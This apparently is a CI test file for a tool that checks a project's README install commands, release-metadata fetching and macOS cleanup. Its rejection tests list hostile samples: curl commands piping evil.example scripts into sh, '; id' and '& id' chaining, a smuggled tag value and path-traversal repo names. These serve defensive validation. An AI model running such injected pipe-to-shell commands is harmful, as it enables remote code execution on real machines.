// DI11 (#226): tests for verbatim README install command extraction, install-check target resolution,
// bounded HTTPS redirect fetching, and macOS LaunchServices zero-registration verification (`--expect-none`).

import { describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { checkLaunchServices } from "../macos/clean-launchservices";
import {
  extractFormulaVersion,
  extractReadmeInstallCommands,
  fetchTextBounded,
  resolveInstallCheckPlan,
  type FetchFn,
} from "./extract-readme-install";

const REPO_ROOT = resolve(import.meta.dir, "../..");

function makeReadme(opts: {
  channel?: "beta" | "stable";
  dockerChannel?: "beta" | "stable";
  includeHomebrew?: boolean | "install-only";
  extraInstall?: string;
} = {}): string {
  const ch = opts.channel ?? "beta";
  const dch = opts.dockerChannel ?? ch;
  const hb =
    opts.includeHomebrew === true
      ? `\`\`\`sh
brew install fnetai/tap/avioos
\`\`\`

\`\`\`sh
brew upgrade avioos
\`\`\`

\`\`\`sh
brew uninstall avioos
\`\`\``
      : opts.includeHomebrew === "install-only"
        ? `\`\`\`sh
brew install fnetai/tap/avioos
\`\`\``
        : "Homebrew (`fnetai/tap/avioos`) is not published yet.";
  return `# Atom

## Installing avioos

### macOS & Linux

\`\`\`sh
${opts.extraInstall ?? `curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://github.com/fnetai/atom/releases/download/${ch}/install.sh | sh`}
\`\`\`

\`\`\`sh
avioos --version
\`\`\`

\`\`\`sh
avioos start
avioos open
\`\`\`

\`\`\`sh
avioos update
\`\`\`

\`\`\`sh
avioos uninstall
\`\`\`

### Windows

Planned.

### Package managers

${hb}

### Docker

\`\`\`sh
docker run --rm ghcr.io/fnetai/avioos:${dch} --version
\`\`\`

\`\`\`sh
docker pull ghcr.io/fnetai/avioos:${dch}
docker stop avioos
\`\`\`

## Working on it
`;
}

function mockFetch(routes: Record<string, { status: number; body?: string; headers?: Record<string, string> }>): FetchFn {
  return async input => {
    const url = typeof input === "string" ? input : input.toString();
    const hit = routes[url];
    if (!hit) return new Response("not found", { status: 404 });
    return new Response(hit.body ?? "", { status: hit.status, headers: hit.headers });
  };
}

describe("DI11 (#226): scripts/ci/extract-readme-install.ts", () => {
  test("extracts verbatim commands from the real repository README.md", () => {
    const readme = readFileSync(join(REPO_ROOT, "README.md"), "utf8");
    const cmds = extractReadmeInstallCommands(readme);
    expect(cmds.channel).toBe("beta");
    expect(cmds.installCmd).toBe(
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
    );
    expect(cmds.versionCmd).toBe("avioos --version");
    expect(cmds.startCmd).toBe("avioos start");
    expect(cmds.updateCmd).toBe("avioos update");
    expect(cmds.uninstallCmd).toBe("avioos uninstall");
    expect(cmds.homebrewInstallCmd).toBe("brew install fnetai/tap/avioos");
    expect(cmds.homebrewUpgradeCmd).toBe("brew upgrade avioos");
    expect(cmds.homebrewUninstallCmd).toBe("brew uninstall avioos");
    expect(cmds.dockerVersionCmd).toBe("docker run --rm ghcr.io/fnetai/avioos:beta --version");
    expect(cmds.dockerImage).toBe("ghcr.io/fnetai/avioos:beta");
    expect(cmds.dockerPullCmd).toBe("docker pull ghcr.io/fnetai/avioos:beta");
  });

  test("extracts stable + full Homebrew commands and rejects drift, placeholders, smuggling, or incomplete Homebrew docs", () => {
    const stableWithBrew = extractReadmeInstallCommands(makeReadme({ channel: "stable", includeHomebrew: true }));
    expect(stableWithBrew.channel).toBe("stable");
    expect(stableWithBrew.homebrewInstallCmd).toBe("brew install fnetai/tap/avioos");
    expect(stableWithBrew.homebrewUpgradeCmd).toBe("brew upgrade avioos");
    expect(stableWithBrew.homebrewUninstallCmd).toBe("brew uninstall avioos");
    expect(stableWithBrew.dockerImage).toBe("ghcr.io/fnetai/avioos:stable");

    // Incomplete Homebrew docs (missing upgrade/uninstall) must fail
    expect(() => extractReadmeInstallCommands(makeReadme({ includeHomebrew: "install-only" }))).toThrow(
      /all three Homebrew commands/i,
    );
    // Channel mismatch between curl and Docker must fail
    expect(() => extractReadmeInstallCommands(makeReadme({ channel: "beta", dockerChannel: "stable" }))).toThrow(
      /channel mismatch/i,
    );
    // `<version>` placeholder must fail
    expect(() =>
      extractReadmeInstallCommands(makeReadme({ extraInstall: "curl https://example.com/<version>/install.sh | sh" })),
    ).toThrow(/<version>/);

    // Hardened exact-shape allowlist rejects every smuggling & drift variant:
    const rejectedInstalls = [
      // Missing --proto-redir '=https'
      "curl --proto '=https' --tlsv1.2 -fsSL https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
      // Semicolon chaining
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://github.com/fnetai/atom/releases/download/beta/install.sh | sh; id",
      // Extra pipe smuggling
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://evil.example/a | sh | curl https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
      // Single-& background command chaining
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://evil.example/a & id & curl https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
      // Multi-URL concatenation into sh
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://evil.example/pwn.sh https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
      // Extra curl flags (-x proxy / --resolve)
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL -x http://proxy.example https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
      // Untrusted host
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://evil.example/fnetai/atom/releases/download/beta/install.sh | sh",
    ];
    for (const bad of rejectedInstalls) {
      expect(() => extractReadmeInstallCommands(makeReadme({ extraInstall: bad }))).toThrow(
        /exact hardened HTTPS channel installer/,
      );
    }
  });

  test("fetchTextBounded validates manual HTTPS GitHub redirects and enforces streaming 64 KiB cap", async () => {
    // Allowed GitHub -> objects.githubusercontent.com HTTPS redirect passes
    const seenRedirects: string[] = [];
    const ok = await fetchTextBounded("https://github.com/fnetai/atom/releases/download/beta/release.json", async (input, init) => {
      seenRedirects.push(init?.redirect ?? "");
      const url = input.toString();
      if (url === "https://github.com/fnetai/atom/releases/download/beta/release.json") {
        return new Response(null, {
          status: 302,
          headers: { location: "https://objects.githubusercontent.com/assets/release.json" },
        });
      }
      return new Response('{"version":"0.1.0-beta.8","channel":"beta"}', { status: 200 });
    });
    expect(ok.status).toBe(200);
    expect(ok.text).toContain("0.1.0-beta.8");
    expect(seenRedirects).toEqual(["manual", "manual"]);

    // HTTP downgrade redirect rejected
    await expect(
      fetchTextBounded(
        "https://github.com/fnetai/atom/releases/download/beta/release.json",
        mockFetch({
          "https://github.com/fnetai/atom/releases/download/beta/release.json": {
            status: 302,
            headers: { location: "http://objects.githubusercontent.com/assets/release.json" },
          },
        }),
      ),
    ).rejects.toThrow(/HTTPS GitHub URL/);

    // Off-GitHub redirect rejected
    await expect(
      fetchTextBounded(
        "https://github.com/fnetai/atom/releases/download/beta/release.json",
        mockFetch({
          "https://github.com/fnetai/atom/releases/download/beta/release.json": {
            status: 302,
            headers: { location: "https://evil.example/release.json" },
          },
        }),
      ),
    ).rejects.toThrow(/HTTPS GitHub URL/);

    // Redirect loop > 5 hops rejected
    await expect(
      fetchTextBounded("https://github.com/fnetai/atom/releases/download/beta/release.json", async () =>
        new Response(null, { status: 302, headers: { location: "https://github.com/fnetai/atom/releases/download/beta/release.json" } }),
      ),
    ).rejects.toThrow(/Too many redirects/);

    // Content-Length > 64 KiB rejected without reading body
    await expect(
      fetchTextBounded("https://github.com/fnetai/atom/releases/download/beta/release.json", async () =>
        new Response("x", { status: 200, headers: { "content-length": String(70 * 1024) } }),
      ),
    ).rejects.toThrow(/declared .* bytes/);

    // Streaming body > 64 KiB canceled mid-stream without buffering full payload
    let chunksPulled = 0;
    let streamCancelled = false;
    const hugeStream = new ReadableStream<Uint8Array>(
      {
        pull(controller) {
          chunksPulled++;
          controller.enqueue(new Uint8Array(16 * 1024));
        },
        cancel() {
          streamCancelled = true;
        },
      },
      { highWaterMark: 0 },
    );
    await expect(
      fetchTextBounded("https://github.com/fnetai/atom/releases/download/beta/release.json", async () => new Response(hugeStream, { status: 200 })),
    ).rejects.toThrow(/exceeded 65536 bytes/);
    expect(streamCancelled).toBe(true);
    expect(chunksPulled).toBeLessThanOrEqual(6);
  });

  test("resolves pre-stable beta, first-stable transition, post-stable beta, stale tap isolation, and rejects invalid inputs", async () => {
    const betaCmds = extractReadmeInstallCommands(makeReadme({ channel: "beta" }));

    // 1. Pre-stable beta: workflow_dispatch blank -> uses beta without pin; tap 404 -> homebrewPublished=false
    const preStable = await resolveInstallCheckPlan({
      commands: betaCmds,
      eventName: "workflow_dispatch",
      fetchImpl: mockFetch({
        "https://github.com/fnetai/atom/releases/download/beta/release.json": {
          status: 200,
          body: JSON.stringify({ version: "0.1.0-beta.8", channel: "beta" }),
        },
      }),
    });
    expect(preStable.defaultInstallVersion).toBe("0.1.0-beta.8");
    expect(preStable.targetChannelLatestVersion).toBe("0.1.0-beta.8");
    expect(preStable.expectedVersion).toBe("0.1.0-beta.8");
    expect(preStable.pinVersion).toBe("");
    expect(preStable.homebrewPublished).toBe(false);
    expect(preStable.homebrewVersionError).toBe("");
    expect(preStable.readmeHasHomebrew).toBe(false);

    // 2. First stable release (v0.1.0) while README still points to beta:
    // defaultInstallVersion="0.1.0", targetChannelLatestVersion="0.1.0", channelLatestVersion="0.1.0-beta.8", pinVersion=""
    const firstStable = await resolveInstallCheckPlan({
      commands: betaCmds,
      eventName: "workflow_run",
      workflowRunTag: "v0.1.0",
      fetchImpl: mockFetch({
        "https://github.com/fnetai/atom/releases/download/stable/release.json": {
          status: 200,
          body: JSON.stringify({ version: "0.1.0", channel: "stable" }),
        },
        "https://github.com/fnetai/atom/releases/download/beta/release.json": {
          status: 200,
          body: JSON.stringify({ version: "0.1.0-beta.8", channel: "beta" }),
        },
        "https://raw.githubusercontent.com/fnetai/homebrew-tap/main/Formula/avioos.rb": {
          status: 200,
          body: 'class Avioos < Formula\n  version "0.1.0"\nend\n',
        },
      }),
    });
    expect(firstStable.channel).toBe("beta");
    expect(firstStable.channelLatestVersion).toBe("0.1.0-beta.8");
    expect(firstStable.targetChannelLatestVersion).toBe("0.1.0");
    expect(firstStable.defaultInstallVersion).toBe("0.1.0");
    expect(firstStable.expectedVersion).toBe("0.1.0");
    expect(firstStable.pinVersion).toBe("");
    expect(firstStable.homebrewPublished).toBe(true);
    expect(firstStable.homebrewExpectedVersion).toBe("0.1.0");
    expect(firstStable.homebrewVersionError).toBe("");

    // 3. Post-stable beta release: stable 0.1.0 is live, beta 0.2.0-beta.1 ships -> pins beta tag, tap keeps stable 0.1.0
    const postStableBeta = await resolveInstallCheckPlan({
      commands: betaCmds,
      eventName: "workflow_run",
      workflowRunTag: "v0.2.0-beta.1",
      fetchImpl: mockFetch({
        "https://github.com/fnetai/atom/releases/download/stable/release.json": {
          status: 200,
          body: JSON.stringify({ version: "0.1.0", channel: "stable" }),
        },
        "https://github.com/fnetai/atom/releases/download/beta/release.json": {
          status: 200,
          body: JSON.stringify({ version: "0.2.0-beta.1", channel: "beta" }),
        },
        "https://raw.githubusercontent.com/fnetai/homebrew-tap/main/Formula/avioos.rb": {
          status: 200,
          body: 'class Avioos < Formula\n  version "0.1.0"\nend\n',
        },
      }),
    });
    expect(postStableBeta.defaultInstallVersion).toBe("0.1.0");
    expect(postStableBeta.targetChannelLatestVersion).toBe("0.2.0-beta.1");
    expect(postStableBeta.expectedVersion).toBe("0.2.0-beta.1");
    expect(postStableBeta.pinVersion).toBe("v0.2.0-beta.1");
    expect(postStableBeta.homebrewPublished).toBe(true);
    expect(postStableBeta.homebrewExpectedVersion).toBe("0.1.0");
    expect(postStableBeta.homebrewVersionError).toBe("");

    // 4. Stale tap formula records homebrewVersionError instead of aborting resolve (isolates native/alpine/container legs)
    const staleTap = await resolveInstallCheckPlan({
      commands: betaCmds,
      eventName: "workflow_run",
      workflowRunTag: "v0.1.0-beta.8",
      fetchImpl: mockFetch({
        "https://github.com/fnetai/atom/releases/download/beta/release.json": {
          status: 200,
          body: JSON.stringify({ version: "0.1.0-beta.8", channel: "beta" }),
        },
        "https://raw.githubusercontent.com/fnetai/homebrew-tap/main/Formula/avioos.rb": {
          status: 200,
          body: 'class Avioos < Formula\n  version "0.1.0-beta.7"\nend\n',
        },
      }),
    });
    expect(staleTap.homebrewPublished).toBe(true);
    expect(staleTap.homebrewVersionError).toMatch(/0\.1\.0-beta\.7.*expected 0\.1\.0-beta\.8/);

    // 5. Rejects malformed dispatch tag, dot-segment repo names, and untrusted hosts
    await expect(
      resolveInstallCheckPlan({
        commands: betaCmds,
        eventName: "workflow_dispatch",
        dispatchTag: "v0.1.0; id",
        fetchImpl: mockFetch({
          "https://github.com/fnetai/atom/releases/download/beta/release.json": {
            status: 200,
            body: JSON.stringify({ version: "0.1.0-beta.8", channel: "beta" }),
          },
        }),
      }),
    ).rejects.toThrow(/Invalid tag input/);

    for (const badRepo of ["../x", "fnetai/..", "./atom", "fnetai/."]) {
      await expect(
        resolveInstallCheckPlan({
          commands: betaCmds,
          eventName: "workflow_dispatch",
          repo: badRepo,
          fetchImpl: mockFetch({}),
        }),
      ).rejects.toThrow(/Invalid repo/);
    }

    await expect(
      resolveInstallCheckPlan({
        commands: betaCmds,
        eventName: "workflow_dispatch",
        releaseHost: "https://evil.example",
        fetchImpl: mockFetch({}),
      }),
    ).rejects.toThrow(/releaseHost/);
  });

  test("extractFormulaVersion and CLI --field work cleanly", () => {
    expect(extractFormulaVersion('class Avioos < Formula\n  version "0.1.0-beta.8"\nend\n')).toBe("0.1.0-beta.8");
    expect(() => extractFormulaVersion('class Avioos < Formula\nend\n')).toThrow(/exactly one version/);

    const cli = Bun.spawnSync(["bun", join(REPO_ROOT, "scripts/ci/extract-readme-install.ts"), "--field", "install_cmd"], {
      cwd: REPO_ROOT,
      stdout: "pipe",
      stderr: "pipe",
    });
    expect(cli.exitCode).toBe(0);
    expect(cli.stdout.toString("utf8").trim()).toBe(
      "curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL https://github.com/fnetai/atom/releases/download/beta/install.sh | sh",
    );
  });

  test("clean-launchservices checkLaunchServices({ expectNone: true }) flags any leftover com.avioos.avioos* registration", () => {
    const empty = checkLaunchServices({
      expectNone: true,
      dumpText: "----\nbundle id: 1\nidentifier: com.apple.Finder\npath: /System/Library/CoreServices/Finder.app\n",
    });
    expect(empty.entries).toEqual([]);
    expect(empty.stale).toEqual([]);

    const leftoverDump = `----
bundle id: 42
identifier: com.avioos.avioos
path: /Users/runner/Applications/avioos.app (0x1)
----
bundle id: 43
identifier: com.avioos.avioos.notify
path: /Users/runner/Applications/avioos.app/Contents/Helpers/avioos-notify.app (0x2)
`;
    const leftover = checkLaunchServices({ expectNone: true, dumpText: leftoverDump });
    expect(leftover.entries.length).toBe(2);
    expect(leftover.stale.length).toBe(2);

    // CLI rejects combining --expect-none with --check or --keep
    const badCombo = Bun.spawnSync(
      ["bun", join(REPO_ROOT, "scripts/macos/clean-launchservices.ts"), "--expect-none", "--check"],
      { cwd: REPO_ROOT, stdout: "pipe", stderr: "pipe" },
    );
    expect(badCombo.exitCode).toBe(2);

    const scratch = mkdtempSync(join(tmpdir(), "atom-ls-help-"));
    try {
      const help = Bun.spawnSync(["bun", join(REPO_ROOT, "scripts/macos/clean-launchservices.ts"), "--help"], {
        cwd: scratch,
        stdout: "pipe",
        stderr: "pipe",
      });
      expect(help.exitCode).toBe(0);
      expect(help.stdout.toString("utf8")).toContain("--expect-none");
    } finally {
      rmSync(scratch, { recursive: true, force: true });
    }
  });
});
